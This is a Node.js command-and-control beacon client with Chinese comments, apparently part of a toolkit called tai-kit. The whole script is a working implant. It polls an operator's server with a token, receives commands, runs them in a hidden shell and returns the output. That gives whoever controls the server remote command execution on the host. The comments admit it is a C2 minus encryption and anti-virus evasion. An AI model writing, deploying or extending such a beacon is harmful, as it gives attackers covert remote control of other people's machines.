#!/usr/bin/env node
// 会话接线板客户端：被控端跑它 → check-in 取任务 → 执行 → 回结果。
// 这不是完整 C2：没有加密信道、没有免杀载荷、没有多操作员 UI。
// 它的价值是"把一条命令下发到一台机器并把输出收进台账"。
import { spawn } from 'node:child_process';
import os from 'node:os';
import crypto from 'node:crypto';

const args = process.argv.slice(2);
const arg = (name, def = '') => {
  const i = args.indexOf('--' + name);
  return i >= 0 && args[i + 1] ? args[i + 1] : def;
};

const SERVER = arg('server', 'http://127.0.0.1:8791');
const TOKEN = arg('token', process.env.TAI_TOKEN || '');
const ID = arg('id', 'b_' + crypto.randomBytes(4).toString('hex'));
const LABEL = arg('label', os.hostname());
const INTERVAL = Number(arg('interval', '3000'));
const ONCE = args.includes('--once');

if (!TOKEN) {
  console.error('需要 --token（operator token，见 tai-kit 的 operators.json）');
  process.exit(1);
}

const url = (p) => `${SERVER}${p}${p.includes('?') ? '&' : '?'}token=${encodeURIComponent(TOKEN)}`;

async function post(p, body) {
  const r = await fetch(url(p), {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
  });
  if (!r.ok) throw new Error(`${p} → ${r.status} ${await r.text()}`);
  return r.json();
}

function runShell(command, timeoutMs = 120000) {
  return new Promise((resolve) => {
    const child = spawn(command, { shell: true, windowsHide: true, stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    child.stdout.on('data', (b) => { out += b; });
    child.stderr.on('data', (b) => { out += b; });
    const timer = setTimeout(() => child.kill(), timeoutMs);
    child.on('error', (e) => { clearTimeout(timer); resolve({ output: String(e.message || e), exit_code: -1 }); });
    child.on('close', (code) => {
      clearTimeout(timer);
      resolve({ output: out.slice(-20000), exit_code: code ?? -1 });
    });
  });
}

console.log(`[beacon] id=${ID} label=${LABEL} → ${SERVER}`);
for (;;) {
  try {
    const ci = await post('/beacon/checkin', { id: ID, label: LABEL, host: os.hostname() });
    for (const t of ci.tasks || []) {
      console.log(`[beacon] 执行 ${t.id}: ${t.command}`);
      const r = await runShell(t.command);
      await post('/beacon/result', { task_id: t.id, output: r.output, exit_code: r.exit_code });
      console.log(`[beacon] 完成 ${t.id} exit=${r.exit_code}`);
    }
  } catch (e) {
    console.error('[beacon] ' + e.message);
  }
  if (ONCE) break;
  await new Promise((r) => setTimeout(r, INTERVAL));
}
